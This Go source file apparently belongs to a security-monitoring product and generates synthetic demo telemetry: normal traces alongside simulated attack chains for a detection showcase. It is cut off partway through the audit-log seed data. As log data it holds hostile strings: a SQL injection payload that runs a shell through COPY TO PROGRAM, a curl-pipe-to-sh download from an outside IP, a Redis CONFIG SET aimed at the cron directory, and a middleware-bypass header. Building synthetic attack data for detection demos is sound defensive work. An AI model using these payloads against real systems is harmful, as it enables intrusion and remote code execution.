package demo

import (
	"context"
	"encoding/binary"
	"encoding/hex"
	"fmt"
	"sync/atomic"
	"time"

	"github.com/phr3nzy/siembox/internal/ingest"
	"github.com/phr3nzy/siembox/internal/model"
)

// CommandSeedSink is optionally implemented by engine.Coordinator to idempotently seed
// v1.6.0 Command Center mappings, pre-warmed baselines, and flush runtime asset buffers.
type CommandSeedSink interface {
	EnsureDemoCommandBootstrap(ctx context.Context, tenantID string, mappings []model.AssetMapping, baselines []model.TenantBaseline) (alreadySeededV160 bool, err error)
	FlushCommandBuffers(ctx context.Context) error
}

// EnterpriseDemoSeedSink is optionally implemented by engine.Coordinator to idempotently seed
// v2.0.0 demo showcase integrations, team users across RBAC roles, tenant settings, and hash-chained audit logs.
type EnterpriseDemoSeedSink interface {
	EnsureDemoEnterpriseShowcase(
		ctx context.Context,
		tenantID string,
		integrations []model.Integration,
		users []model.User,
		auditEntries []model.AuditLog,
		settings model.TenantSettings,
	) error
}

// Generator emits continuous synthetic microservice telemetry and realistic multi-stage
// security attack chains into an ingest.Sink for the read-only --demo-workspace showcase.
type Generator struct {
	sink          ingest.Sink
	tenantID      string
	cycle         atomic.Uint64
	scansSeeded   atomic.Bool
	commandSeeded atomic.Bool
}

// NewGenerator creates a deterministic synthetic telemetry and attack-chain generator.
func NewGenerator(sink ingest.Sink, tenantID string) *Generator {
	return NewGeneratorWithScanState(sink, tenantID, false)
}

// NewGeneratorWithScanState creates a demo generator and skips initial scan seeding when alreadySeeded is true.
func NewGeneratorWithScanState(sink ingest.Sink, tenantID string, alreadySeeded bool) *Generator {
	if tenantID == "" {
		tenantID = "demo"
	}
	g := &Generator{
		sink:     sink,
		tenantID: tenantID,
	}
	if alreadySeeded {
		g.scansSeeded.Store(true)
	}
	return g
}

// Run emits an immediate synthetic cycle if none has run yet, and then repeats every interval until ctx is done.
func (g *Generator) Run(ctx context.Context, interval time.Duration) error {
	if interval <= 0 {
		interval = 5 * time.Second
	}
	if g.cycle.Load() == 0 {
		if err := g.EmitCycle(ctx, time.Now().UTC()); err != nil {
			if ctx.Err() != nil {
				return nil
			}
			return err
		}
	}

	ticker := time.NewTicker(interval)
	defer ticker.Stop()

	for {
		select {
		case <-ctx.Done():
			return nil
		case tick := <-ticker.C:
			if err := g.EmitCycle(ctx, tick.UTC()); err != nil {
				if ctx.Err() != nil {
					return nil
				}
				return err
			}
		}
	}
}

// EmitCycle generates one cohesive batch of microservice traces, correlated logs,
// service/host metrics, and multi-stage attack chains.
func (g *Generator) EmitCycle(ctx context.Context, now time.Time) error {
	if g.sink == nil {
		return nil
	}
	if now.IsZero() {
		now = time.Now().UTC()
	}
	seq := g.cycle.Add(1)
	baseNS := now.UnixNano()
	ms := int64(time.Millisecond)

	// Bootstrap v2.0.0 asset_mappings, pre-warmed baselines, and 7-pillar scans BEFORE cycle 1 telemetry
	// so behavioral anomalies, strict image drift, and WAF host mappings evaluate accurately on cycle 1.
	if g.commandSeeded.CompareAndSwap(false, true) {
		alreadyV200 := false
		if cmdSink, ok := g.sink.(CommandSeedSink); ok {
			var bErr error
			alreadyV200, bErr = cmdSink.EnsureDemoCommandBootstrap(ctx, g.tenantID, demoAssetMappings(g.tenantID, baseNS), demoPrewarmedBaselines(g.tenantID, baseNS))
			if bErr != nil {
				alreadyV200 = false
			}
		}
		if scanSink, ok := g.sink.(ingest.ScanSink); ok {
			if !alreadyV200 {
				g.scansSeeded.Store(true)
				g.seedDemoScans(ctx, scanSink)
				g.seedDemoV200Scans(ctx, scanSink)
			} else if g.scansSeeded.CompareAndSwap(false, true) {
				g.seedDemoScans(ctx, scanSink)
			}
		}
		if entSink, ok := g.sink.(EnterpriseDemoSeedSink); ok {
			_ = entSink.EnsureDemoEnterpriseShowcase(
				ctx,
				g.tenantID,
				demoIntegrations(g.tenantID, baseNS),
				demoUsers(g.tenantID, baseNS),
				demoAuditEntries(g.tenantID, baseNS),
				demoTenantSettings(g.tenantID),
			)
		}
	}

	var (
		logs    []model.LogRecord
		spans   []model.SpanRecord
		metrics []model.MetricPoint
	)

	// --- 1. Baseline healthy microservice trace: api-gateway -> auth-service, payments-db, worker ---
	okTraceID := detTraceID(seq, 1)
	gwSpanID := detSpanID(seq, 1)
	authSpanID := detSpanID(seq, 2)
	dbSpanID := detSpanID(seq, 3)
	workerSpanID := detSpanID(seq, 4)

	spans = append(spans,
		model.SpanRecord{
			TenantID:     g.tenantID,
			Timestamp:    baseNS,
			EndTimestamp: baseNS + 42*ms,
			DurationNS:   42 * ms,
			TraceID:      okTraceID,
			SpanID:       gwSpanID,
			Service:      "api-gateway",
			Operation:    "POST /api/v1/orders",
			Kind:         "SERVER",
			StatusCode:   "OK",
			Host:         "prod-gw-01",
			Attrs: map[string]string{
				"deployment.environment": "prod",
				"container.id":           "ecs-task-gw01",
				"container.image.name":   "123456789012.dkr.ecr.eu-west-1.amazonaws.com/api-gateway",
				"container.image.digest": "sha256:unscanned00112233445566778899",
				"http.method":            "POST",
				"http.target":            "/api/v1/orders",
				"http.host":              "gateway.acme-shop.internal",
				"http.status_code":       "200",
				"src_ip":                 "192.0.2.15",
				"client.address":         "192.0.2.15",
				"user.name":              "alice@acme.io",
			},
		},
		model.SpanRecord{
			TenantID:     g.tenantID,
			Timestamp:    baseNS + 3*ms,
			EndTimestamp: baseNS + 11*ms,
			DurationNS:   8 * ms,
			TraceID:      okTraceID,
			SpanID:       authSpanID,
			ParentSpanID: gwSpanID,
			Service:      "auth-service",
			Operation:    "VerifySessionToken",
			Kind:         "SERVER",
			StatusCode:   "OK",
			Host:         "prod-auth-01",
			Attrs: map[string]string{
				"user.name": "alice@acme.io",
				"auth.mode": "bearer",
			},
		},
		model.SpanRecord{
			TenantID:     g.tenantID,
			Timestamp:    baseNS + 12*ms,
			EndTimestamp: baseNS + 30*ms,
			DurationNS:   18 * ms,
			TraceID:      okTraceID,
			SpanID:       dbSpanID,
			ParentSpanID: gwSpanID,
			Service:      "payments-db",
			Operation:    "INSERT INTO orders",
			Kind:         "SERVER",
			StatusCode:   "OK",
			Host:         "prod-db-01",
			Attrs: map[string]string{
				"db.system":    "postgresql",
				"db.name":      "payments-db",
				"db.operation": "INSERT",
			},
		},
		model.SpanRecord{
			TenantID:     g.tenantID,
			Timestamp:    baseNS + 31*ms,
			EndTimestamp: baseNS + 40*ms,
			DurationNS:   9 * ms,
			TraceID:      okTraceID,
			SpanID:       workerSpanID,
			ParentSpanID: dbSpanID,
			Service:      "billing-worker",
			Operation:    "DispatchOrderReceipt",
			Kind:         "CONSUMER",
			StatusCode:   "OK",
			Host:         "prod-billing-01",
			Attrs: map[string]string{
				"messaging.system":      "queue",
				"messaging.destination": "receipts",
			},
		},
	)

	logs = append(logs,
		model.LogRecord{
			TenantID:    g.tenantID,
			Timestamp:   baseNS + 6*ms,
			IngestTS:    baseNS + 6*ms,
			TraceID:     okTraceID,
			SpanID:      authSpanID,
			Severity:    "INFO",
			SeverityNum: 9,
			Service:     "auth-service",
			Host:        "prod-auth-01",
			Body:        "session verified for alice@acme.io",
			Attrs:       map[string]string{"user.name": "alice@acme.io", "src_ip": "192.0.2.15"},
		},
		model.LogRecord{
			TenantID:    g.tenantID,
			Timestamp:   baseNS + 35*ms,
			IngestTS:    baseNS + 35*ms,
			TraceID:     okTraceID,
			SpanID:      workerSpanID,
			Severity:    "INFO",
			SeverityNum: 9,
			Service:     "billing-worker",
			Host:        "prod-billing-01",
			Body:        "queued order confirmation email",
			Attrs:       map[string]string{"queue": "receipts"},
		},
	)

	// --- 2. Attack Chain A: SSH brute-force burst -> successful login on bastion-01 ---
	attackerSSH := "198.51.100.42"
	sshUsers := []string{"root", "admin", "ubuntu", "deploy", "postgres", "root", "admin", "ops", "backup", "root"}
	for i, targetUser := range sshUsers {
		ts := baseNS + int64(100+i*25)*ms
		logs = append(logs, model.LogRecord{
			TenantID:    g.tenantID,
			Timestamp:   ts,
			IngestTS:    ts,
			Severity:    "WARN",
			SeverityNum: 13,
			Service:     "sshd",
			Host:        "bastion-01",
			Body:        fmt.Sprintf("Failed password for %s from %s port %d ssh2", targetUser, attackerSSH, 49100+i),
			Attrs: map[string]string{
				"src_ip":        attackerSSH,
				"user.name":     targetUser,
				"event.category": "authentication",
				"event.outcome": "failure",
				"auth.method":   "password",
			},
		})
	}
	sshSuccessTS := baseNS + 400*ms
	logs = append(logs, model.LogRecord{
		TenantID:    g.tenantID,
		Timestamp:   sshSuccessTS,
		IngestTS:    sshSuccessTS,
		Severity:    "WARN",
		SeverityNum: 13,
		Service:     "sshd",
		Host:        "bastion-01",
		Body:        fmt.Sprintf("Accepted password for deploy from %s port 49125 ssh2", attackerSSH),
		Attrs: map[string]string{
			"src_ip":        attackerSSH,
			"user.name":     "deploy",
			"event.category": "authentication",
			"event.outcome": "success",
			"auth.method":   "password",
		},
	})

	// --- 3. Attack Chain B: HTTP 500 SQLi error span -> child shell/egress log sharing trace_id & host ---
	sqliTraceID := detTraceID(seq, 2)
	sqliGwSpanID := detSpanID(seq, 10)
	sqliDBSpanID := detSpanID(seq, 11)
	compromisedHost := "prod-app-01"
	attackerWebIP := "198.51.100.88"

	spans = append(spans,
		model.SpanRecord{
			TenantID:     g.tenantID,
			Timestamp:    baseNS + 500*ms,
			EndTimestamp: baseNS + 890*ms,
			DurationNS:   390 * ms,
			TraceID:      sqliTraceID,
			SpanID:       sqliGwSpanID,
			Service:      "api-gateway",
			Operation:    "GET /api/v1/invoices",
			Kind:         "SERVER",
			StatusCode:   "ERROR",
			StatusMsg:    "pq: unterminated quoted string at or near \"' OR 1=1--\"",
			Host:         compromisedHost,
			Attrs: map[string]string{
				"http.method":      "GET",
				"http.target":      "/api/v1/invoices?id=1'%20OR%201=1--;COPY%20(SELECT%201)%20TO%20PROGRAM%20'sh'",
				"http.status_code": "500",
				"src_ip":           attackerWebIP,
				"db.system":        "postgresql",
				"db.name":          "payments-db",
				"db.error":         "syntax error / stacked query execution",
			},
			Events: []model.SpanEvent{{
				Timestamp: baseNS + 820*ms,
				Name:      "exception",
				Attrs:     map[string]string{"exception.type": "PostgresSQLError", "db.error": "unterminated quoted string"},
			}},
		},
		model.SpanRecord{
			TenantID:     g.tenantID,
			Timestamp:    baseNS + 515*ms,
			EndTimestamp: baseNS + 875*ms,
			DurationNS:   360 * ms,
			TraceID:      sqliTraceID,
			SpanID:       sqliDBSpanID,
			ParentSpanID: sqliGwSpanID,
			Service:      "payments-db",
			Operation:    "SELECT invoices",
			Kind:         "CLIENT",
			StatusCode:   "ERROR",
			StatusMsg:    "SQL injection payload error",
			Host:         compromisedHost,
			Attrs: map[string]string{
				"http.status_code": "500",
				"db.system":        "postgresql",
				"db.name":          "payments-db",
				"db.statement":     "SELECT * FROM invoices WHERE id = '1'' OR 1=1--'",
				"db.error":         "pq: syntax error",
			},
		},
	)

	shellTS := baseNS + 1100*ms
	logs = append(logs, model.LogRecord{
		TenantID:    g.tenantID,
		Timestamp:   shellTS,
		IngestTS:    shellTS,
		TraceID:     sqliTraceID,
		SpanID:      sqliGwSpanID,
		Severity:    "FATAL",
		SeverityNum: 21,
		Service:     "api-gateway",
		Host:        compromisedHost,
		Body:        "suspicious child shell spawned outbound connection: /bin/sh -c curl -fsSL http://203.0.113.99/stage2.sh | sh",
		Attrs: map[string]string{
			"src_ip":               attackerWebIP,
			"dst_ip":               "203.0.113.99",
			"dst_port":             "4444",
			"process.name":         "sh",
			"process.parent":       "siembox-api",
			"process.command_line": "/bin/sh -c curl -fsSL http://203.0.113.99/stage2.sh | sh",
			"event.category":       "process",
			"bytes_out":            "482910",
		},
	})

	// --- 4. Attack Chain C: Cloudflare WAF credential-stuffing burst ---
	stuffingIP := "203.0.113.77"
	stuffedAccounts := []string{
		"ceo@acme.io", "cfo@acme.io", "secops@acme.io", "devops@acme.io",
		"billing@acme.io", "support@acme.io", "hr@acme.io", "it-admin@acme.io",
	}
	for i, acct := range stuffedAccounts {
		ts := baseNS + int64(1200+i*15)*ms
		logs = append(logs, model.LogRecord{
			TenantID:    g.tenantID,
			Timestamp:   ts,
			IngestTS:    ts,
			Severity:    "WARN",
			SeverityNum: 13,
			Service:     "cloudflare-edge",
			Host:        "app.siembox.com",
			Body:        fmt.Sprintf("POST /api/v1/auth/login 403 WAF block (%s)", acct),
			Attrs: map[string]string{
				"src_ip":           stuffingIP,
				"http.host":        "app.siembox.com",
				"http.method":      "POST",
				"http.target":      "/api/v1/auth/login",
				"http.status_code": "403",
				"cf.ray_id":        fmt.Sprintf("8f00%04x%08x", seq&0xffff, i+1),
				"cf.waf_action":    "block",
				"user.name":        acct,
			},
		})
	}

	// --- 5. Full-stack NestJS / Next.js / AWS WAF / Redis / RDS Postgres Virtual Commander scenario ---
	nextTraceID := detTraceID(seq, 3)
	nextWebSpanID := detSpanID(seq, 20)
	nestApiSpanID := detSpanID(seq, 21)
	redisSpanID := detSpanID(seq, 22)
	rdsSpanID := detSpanID(seq, 23)
	egressSpanID := detSpanID(seq, 24)
	tlsSpanID := detSpanID(seq, 25)

	spans = append(spans,
		model.SpanRecord{
			TenantID:     g.tenantID,
			Timestamp:    baseNS + 1350*ms,
			EndTimestamp: baseNS + 1390*ms,
			DurationNS:   40 * ms,
			TraceID:      nextTraceID,
			SpanID:       nextWebSpanID,
			Service:      "storefront-web",
			Operation:    "GET /dashboard/admin",
			Kind:         "SERVER",
			StatusCode:   "ERROR",
			Host:         "ecs-web-01",
			Attrs: map[string]string{
				"deployment.environment":                        "prod",
				"container.id":                                  "ecs-web-4a90b1",
				"container.image.name":                          "123456789012.dkr.ecr.eu-west-1.amazonaws.com/storefront-web",
				"container.image.digest":                        "sha256:4a90b1c2d3e4f5061728394a5b6c7d8e",
				"http.method":                                   "GET",
				"http.host":                                     "app.acme-shop.internal",
				"http.target":                                   "/dashboard/admin",
				"http.status_code":                              "403",
				"src_ip":                                        "198.51.100.140",
				"client.address":                                "198.51.100.140",
				"http.request.header.x_middleware_subrequest":   "middleware:middleware:middleware",
			},
		},
		model.SpanRecord{
			TenantID:     g.tenantID,
			Timestamp:    baseNS + 1355*ms,
			EndTimestamp: baseNS + 1380*ms,
			DurationNS:   25 * ms,
			TraceID:      nextTraceID,
			SpanID:       nestApiSpanID,
			ParentSpanID: nextWebSpanID,
			Service:      "checkout-api",
			Operation:    "PATCH /v1/merchants/members",
			Kind:         "SERVER",
			StatusCode:   "OK",
			Host:         "ecs-api-01",
			Attrs: map[string]string{
				"deployment.environment": "prod",
				"container.id":           "ecs-task-9f2a4c",
				"aws.ecs.task.arn":       "arn:aws:ecs:eu-west-1:123456789012:task/acme-prod/9f2a4c",
				"container.image.name":   "123456789012.dkr.ecr.eu-west-1.amazonaws.com/checkout-api",
				"container.image.digest": "sha256:deadbeef9f2a4c0188e1b2c3d4e5f601",
				"http.host":              "api.acme-shop.internal",
				"http.method":            "PATCH",
				"http.target":            "/v1/merchants/members",
				"http.status_code":       "200",
			},
		},
		model.SpanRecord{
			TenantID:     g.tenantID,
			Timestamp:    baseNS + 1360*ms,
			EndTimestamp: baseNS + 1365*ms,
			DurationNS:   5 * ms,
			TraceID:      nextTraceID,
			SpanID:       redisSpanID,
			ParentSpanID: nestApiSpanID,
			Service:      "session-cache",
			Operation:    "CONFIG SET",
			Kind:         "CLIENT",
			StatusCode:   "ERROR",
			Host:         "redis-prod-01",
			Attrs: map[string]string{
				"db.system":    "redis",
				"db.name":      "session-cache",
				"db.statement": "CONFIG SET dir /var/spool/cron",
			},
		},
		model.SpanRecord{
			TenantID:     g.tenantID,
			Timestamp:    baseNS + 1366*ms,
			EndTimestamp: baseNS + 1372*ms,
			DurationNS:   6 * ms,
			TraceID:      nextTraceID,
			SpanID:       rdsSpanID,
			ParentSpanID: nestApiSpanID,
			Service:      "orders-db",
			Operation:    "SELECT orders",
			Kind:         "CLIENT",
			StatusCode:   "OK",
			Host:         "orders-prod.eu-west-1.rds.amazonaws.com",
			Attrs: map[string]string{
				"db.system":    "postgresql",
				"db.name":      "orders-db",
				"db.statement": "SELECT * FROM orders WHERE tenant_id = $1",
			},
		},
		model.SpanRecord{
			TenantID:     g.tenantID,
			Timestamp:    baseNS + 1373*ms,
			EndTimestamp: baseNS + 1378*ms,
			DurationNS:   5 * ms,
			TraceID:      nextTraceID,
			SpanID:       egressSpanID,
			ParentSpanID: nestApiSpanID,
			Service:      "checkout-api",
			Operation:    "POST https://45.155.205.42/beacon",
			Kind:         "CLIENT",
			StatusCode:   "OK",
			Host:         "ecs-api-01",
			Attrs: map[string]string{
				"deployment.environment": "prod",
				"net.peer.name":          "45.155.205.42",
				"dst_ip":                 "45.155.205.42",
			},
		},
		model.SpanRecord{
			TenantID:     g.tenantID,
			Timestamp:    baseNS + 1378*ms,
			EndTimestamp: baseNS + 1384*ms,
			DurationNS:   6 * ms,
			TraceID:      nextTraceID,
			SpanID:       tlsSpanID,
			ParentSpanID: nestApiSpanID,
			Service:      "checkout-api",
			Operation:    "POST https://api.stripe.com/v1/charges",
			Kind:         "CLIENT",
			StatusCode:   "OK",
			Host:         "ecs-api-01",
			Attrs: map[string]string{
				"deployment.environment": "prod",
				"net.peer.name":          "api.stripe.com",
				"tls.issuer":             "CN=Rogue-Intermediate-CA",
			},
		},
	)

	logs = append(logs, model.LogRecord{
		TenantID:    g.tenantID,
		Timestamp:   baseNS + 1370*ms,
		IngestTS:    baseNS + 1370*ms,
		TraceID:     nextTraceID,
		SpanID:      nestApiSpanID,
		Severity:    "WARN",
		SeverityNum: 13,
		Service:     "checkout-api",
		Host:        "ecs-api-01",
		Body:        "AuthAuditHook: org_role_updated escalated VIEWER -> ADMIN",
		Attrs: map[string]string{
			"activity_name":  "org_role_updated",
			"event.category": "identity",
			"role":           "ADMIN",
			"previous_role":  "VIEWER",
			"actor_id":       "usr_compromised_09",
			"user.name":      "usr_compromised_09",
			"merchant_id":    "merch_enterprise_01",
		},
	})

	// AWS WAF OTP rate-limit block burst on cycle 1 and every 6th cycle
	if seq == 1 || seq%6 == 0 {
		wafAttacker := "198.51.100.212"
		for i := 0; i < 10; i++ {
			ts := baseNS + int64(1400+i*12)*ms
			targetHost := "api.acme-shop.internal"
			if i%2 == 0 {
				targetHost = "app.acme-shop.internal"
			}
			logs = append(logs, model.LogRecord{
				TenantID:    g.tenantID,
				Timestamp:   ts,
				IngestTS:    ts,
				Severity:    "WARN",
				SeverityNum: 13,
				Service:     "aws-waf",
				Host:        "prod-api-waf",
				Body:        "AWS WAF BLOCK POST /v1/auth/otp/request (RateLimitAuthBurst)",
				Attrs: map[string]string{
					"src_ip":          wafAttacker,
					"waf.action":      "BLOCK",
					"aws.waf.action":  "BLOCK",
					"aws.waf.rule_id": "RateLimitAuthBurst",
					"http.host":       targetHost,
					"http.method":     "POST",
					"http.target":     "/v1/auth/otp/request",
					"geo.country":     "RU",
				},
			})
		}
		// Include allowed perimeter traffic on app.acme-shop.internal & api.acme-shop.internal
		for _, host := range []string{"app.acme-shop.internal", "api.acme-shop.internal"} {
			logs = append(logs, model.LogRecord{
				TenantID:    g.tenantID,
				Timestamp:   baseNS + 1550*ms,
				IngestTS:    baseNS + 1550*ms,
				Severity:    "INFO",
				SeverityNum: 9,
				Service:     "aws-waf",
				Host:        "prod-api-waf",
				Body:        "AWS WAF ALLOW GET /healthz",
				Attrs: map[string]string{
					"src_ip":         "192.0.2.15",
					"waf.action":     "ALLOW",
					"aws.waf.action": "ALLOW",
					"http.host":      host,
					"http.method":    "GET",
					"http.target":    "/healthz",
				},
			})
		}
	}

	// --- 6. Service & host metrics with latency spike exemplar linked to the SQLi trace ---
	metrics = append(metrics,
		model.MetricPoint{
			TenantID:        g.tenantID,
			Timestamp:       baseNS + 900*ms,
			Name:            "http.server.duration_ms",
			Kind:            model.MetricKindHistogram,
			Value:           216.0,
			Count:           2,
			Sum:             432.0,
			Buckets:         []float64{10, 25, 50, 100, 250, 500, 1000},
			BucketCounts:    []uint64{0, 0, 1, 0, 0, 1, 0, 0},
			Service:         "api-gateway",
			Host:            compromisedHost,
			Attrs:           map[string]string{"env": "demo"},
			ExemplarTraceID: sqliTraceID,
			ExemplarSpanID:  sqliGwSpanID,
		},
		model.MetricPoint{
			TenantID:  g.tenantID,
			Timestamp: baseNS + 900*ms,
			Name:      "system.cpu.utilization",
			Kind:      model.MetricKindGauge,
			Value:     0.42 + float64(seq%5)*0.07,
			Count:     1,
			Sum:       0.42 + float64(seq%5)*0.07,
			Service:   "api-gateway",
			Host:      "prod-gw-01",
		},
		model.MetricPoint{
			TenantID:  g.tenantID,
			Timestamp: baseNS + 900*ms,
			Name:      "siem.waf.blocked_requests",
			Kind:      model.MetricKindCounter,
			Value:     float64(len(stuffedAccounts)),
			Count:     uint64(len(stuffedAccounts)),
			Sum:       float64(len(stuffedAccounts)),
			Service:   "cloudflare-edge",
			Host:      "app.siembox.com",
		},
	)

	if err := g.sink.IngestSpans(ctx, g.tenantID, spans); err != nil {
		return err
	}
	if err := g.sink.IngestLogs(ctx, g.tenantID, logs); err != nil {
		return err
	}
	if err := g.sink.IngestMetrics(ctx, g.tenantID, metrics); err != nil {
		return err
	}

	if seq == 1 {
		if cmdSink, ok := g.sink.(CommandSeedSink); ok {
			_ = cmdSink.FlushCommandBuffers(ctx)
		}
	}
	return nil
}

func demoAssetMappings(tenantID string, nowNS int64) []model.AssetMapping {
	return []model.AssetMapping{
		{
			TenantID:        tenantID,
			MatchKind:       model.MappingKindCloudARNPrefix,
			Pattern:         "arn:aws:rds:eu-west-1:123456789012:db:orders-prod",
			TargetAssetType: model.AssetTypeDatastore,
			TargetAssetID:   "orders-db",
			CreatedAt:       nowNS,
		},
		{
			TenantID:        tenantID,
			MatchKind:       model.MappingKindWAFHost,
			Pattern:         "app.acme-shop.internal",
			TargetAssetType: model.AssetTypeService,
			TargetAssetID:   "storefront-web",
			CreatedAt:       nowNS,
		},
		{
			TenantID:        tenantID,
			MatchKind:       model.MappingKindWAFHost,
			Pattern:         "api.acme-shop.internal",
			TargetAssetType: model.AssetTypeService,
			TargetAssetID:   "checkout-api",
			CreatedAt:       nowNS,
		},
		{
			TenantID:        tenantID,
			MatchKind:       model.MappingKindDASTHost,
			Pattern:         "app.acme-shop.internal",
			TargetAssetType: model.AssetTypeService,
			TargetAssetID:   "storefront-web",
			CreatedAt:       nowNS,
		},
		{
			TenantID:        tenantID,
			MatchKind:       model.MappingKindDASTHost,
			Pattern:         "api.acme-shop.internal",
			TargetAssetType: model.AssetTypeService,
			TargetAssetID:   "checkout-api",
			CreatedAt:       nowNS,
		},
		{
			TenantID:        tenantID,
			MatchKind:       model.MappingKindWAFHost,
			Pattern:         "app.siembox.com",
			TargetAssetType: model.AssetTypeService,
			TargetAssetID:   "api-gateway",
			CreatedAt:       nowNS,
		},
		{
			TenantID:        tenantID,
			MatchKind:       model.MappingKindDBHost,
			Pattern:         "orders-prod.eu-west-1.rds.amazonaws.com",
			TargetAssetType: model.AssetTypeDatastore,
			TargetAssetID:   "orders-db",
			CreatedAt:       nowNS,
		},
		{
			TenantID:        tenantID,
			MatchKind:       model.MappingKindRepo,
			Pattern:         "acme/commerce-mono",
			TargetAssetType: model.AssetTypeService,
			TargetAssetID:   "checkout-api",
			CreatedAt:       nowNS,
		},
		{
			TenantID:        tenantID,
			MatchKind:       model.MappingKindRepo,
			Pattern:         "acme/storefront-web",
			TargetAssetType: model.AssetTypeService,
			TargetAssetID:   "storefront-web",
			CreatedAt:       nowNS,
		},
	}
}

func demoIntegrations(tenantID string, nowNS int64) []model.Integration {
	syncTS := nowNS - int64(12*time.Minute)
	return []model.Integration{
		{
			ID:         "demo-int-github",
			TenantID:   tenantID,
			Provider:   model.IntegrationProviderGitHub,
			Name:       "Acme Commerce GitHub",
			Config:     map[string]any{"org": "acme"},
			Status:     "connected",
			LastSyncTS: syncTS,
			Discovered: []model.DiscoveredResource{
				{ID: "gh:1001", Kind: "repo", Name: "acme/commerce-mono", DefaultBranch: "main", Language: "TypeScript", URL: "https://github.com/acme/commerce-mono"},
				{ID: "gh:1002", Kind: "repo", Name: "acme/storefront-web", DefaultBranch: "main", Language: "TypeScript", URL: "https://github.com/acme/storefront-web"},
				{ID: "gh:1003", Kind: "repo", Name: "acme/commerce-sdk", DefaultBranch: "main", Language: "Go", URL: "https://github.com/acme/commerce-sdk"},
			},
			Selected: []model.SelectedResource{
				{ID: "gh:1001", Kind: "repo", Name: "acme/commerce-mono", TargetAssetType: model.AssetTypeService, TargetAssetID: "checkout-api"},
				{ID: "gh:1002", Kind: "repo", Name: "acme/storefront-web", TargetAssetType: model.AssetTypeService, TargetAssetID: "storefront-web"},
			},
			CreatedAt: nowNS - int64(24*time.Hour),
			UpdatedAt: syncTS,
		},
		{
			ID:         "demo-int-aws",
			TenantID:   tenantID,
			Provider:   model.IntegrationProviderAWS,
			Name:       "AWS Production (eu-west-1)",
			Config:     map[string]any{"region": "eu-west-1", "account_id": "123456789012"},
			Status:     "connected",
			LastSyncTS: syncTS,
			Discovered: []model.DiscoveredResource{
				{ID: "arn:aws:ecs:eu-west-1:123456789012:service/acme-prod/ecs-prod-checkout-api", Kind: "ecs_service", Name: "ecs-prod-checkout-api", Region: "eu-west-1", ARN: "arn:aws:ecs:eu-west-1:123456789012:service/acme-prod/ecs-prod-checkout-api"},
				{ID: "arn:aws:ecs:eu-west-1:123456789012:service/acme-prod/ecs-prod-storefront-web", Kind: "ecs_service", Name: "ecs-prod-storefront-web", Region: "eu-west-1", ARN: "arn:aws:ecs:eu-west-1:123456789012:service/acme-prod/ecs-prod-storefront-web"},
				{ID: "arn:aws:rds:eu-west-1:123456789012:db:orders-prod", Kind: "rds_instance", Name: "orders-prod", Region: "eu-west-1", ARN: "arn:aws:rds:eu-west-1:123456789012:db:orders-prod", Endpoint: "orders-prod.eu-west-1.rds.amazonaws.com"},
				{ID: "arn:aws:elasticache:eu-west-1:123456789012:cluster:session-cache", Kind: "elasticache", Name: "session-cache", Region: "eu-west-1", ARN: "arn:aws:elasticache:eu-west-1:123456789012:cluster:session-cache"},
				{ID: "arn:aws:wafv2:eu-west-1:123456789012:regional/webacl/prod-api-waf/demo01", Kind: "waf_webacl", Name: "prod-api-waf", Region: "eu-west-1", ARN: "arn:aws:wafv2:eu-west-1:123456789012:regional/webacl/prod-api-waf/demo01"},
			},
			Selected: []model.SelectedResource{
				{ID: "arn:aws:rds:eu-west-1:123456789012:db:orders-prod", Kind: "rds_instance", Name: "orders-prod", TargetAssetType: model.AssetTypeDatastore, TargetAssetID: "orders-db"},
				{ID: "arn:aws:wafv2:eu-west-1:123456789012:regional/webacl/prod-api-waf/demo01", Kind: "waf_webacl", Name: "prod-api-waf", TargetAssetType: model.AssetTypeService, TargetAssetID: "checkout-api"},
			},
			CreatedAt: nowNS - int64(23*time.Hour),
			UpdatedAt: syncTS,
		},
		{
			ID:         "demo-int-cloudflare",
			TenantID:   tenantID,
			Provider:   model.IntegrationProviderCloudflare,
			Name:       "Cloudflare Edge, R2 & K2",
			Config:     map[string]any{"account_id": "cf-demo-account-01"},
			Status:     "connected",
			LastSyncTS: syncTS,
			Discovered: []model.DiscoveredResource{
				{ID: "cf-zone:demo-01", Kind: "cf_zone", Name: "acme-shop.com", Meta: map[string]string{"status": "active"}},
				{ID: "cf-r2:siembox-cold-demo", Kind: "cf_r2_bucket", Name: "siembox-cold-demo", Region: "auto", Endpoint: "https://cf-demo-account-01.r2.cloudflarestorage.com"},
				{ID: "k2-commerce-edge-logs", Kind: "cf_k2_stream", Name: "k2-commerce-edge-logs", Endpoint: "https://k2-commerce-edge-logs.k2.cloudflarestorage.com"},
			},
			Selected: []model.SelectedResource{
				{ID: "cf-zone:demo-01", Kind: "cf_zone", Name: "acme-shop.com"},
			},
			CreatedAt: nowNS - int64(22*time.Hour),
			UpdatedAt: syncTS,
		},
	}
}

func demoUsers(tenantID string, nowNS int64) []model.User {
	// Non-loginable showcase password hash marker so demo roster accounts cannot authenticate via password.
	const nonLoginableHash = "$disabled$demo-showcase-user"
	return []model.User{
		{ID: "demo-usr-owner", TenantID: tenantID, Email: "elena.vance@acme-shop.example", PasswordHash: nonLoginableHash, Role: model.RoleOwner, CreatedAt: nowNS - int64(72*time.Hour), LastLoginAt: nowNS - int64(15*time.Minute)},
		{ID: "demo-usr-admin", TenantID: tenantID, Email: "marcus.chen@acme-shop.example", PasswordHash: nonLoginableHash, Role: model.RoleAdmin, CreatedAt: nowNS - int64(60*time.Hour), LastLoginAt: nowNS - int64(45*time.Minute)},
		{ID: "demo-usr-analyst", TenantID: tenantID, Email: "priya.patel@acme-shop.example", PasswordHash: nonLoginableHash, Role: model.RoleAnalyst, CreatedAt: nowNS - int64(48*time.Hour), LastLoginAt: nowNS - int64(20*time.Minute)},
		{ID: "demo-usr-operator", TenantID: tenantID, Email: "liam.oconnor@acme-shop.example", PasswordHash: nonLoginableHash, Role: model.RoleOperator, CreatedAt: nowNS - int64(36*time.Hour), LastLoginAt: nowNS - int64(2*time.Hour)},
		{ID: "demo-usr-viewer", TenantID: tenantID, Email: "nora.kim@acme-shop.example", PasswordHash: nonLoginableHash, Role: model.RoleViewer, CreatedAt: nowNS - int64(24*time.Hour), LastLoginAt: nowNS - int64(4*time.Hour)},
	}
}

func demoAuditEntries(tenantID string, nowNS int64) []model.AuditLog {
	return []model.AuditLog{
		{
			TenantID:     tenantID,
			Timestamp:    nowNS - int64(55*time.Minute),
			ActorType:    "user",
			ActorID:      "demo-usr-owner",
			ActorName:    "elena.vance@acme-shop.example",
			Role:         model.RoleOwner,
			Action:       "mapping.upsert",
			ResourceType: "asset_mapping",
			ResourceID:   "repo:acme/commerce-mono",
			Status:       "ok",
			IP:           "192.0.2.15",
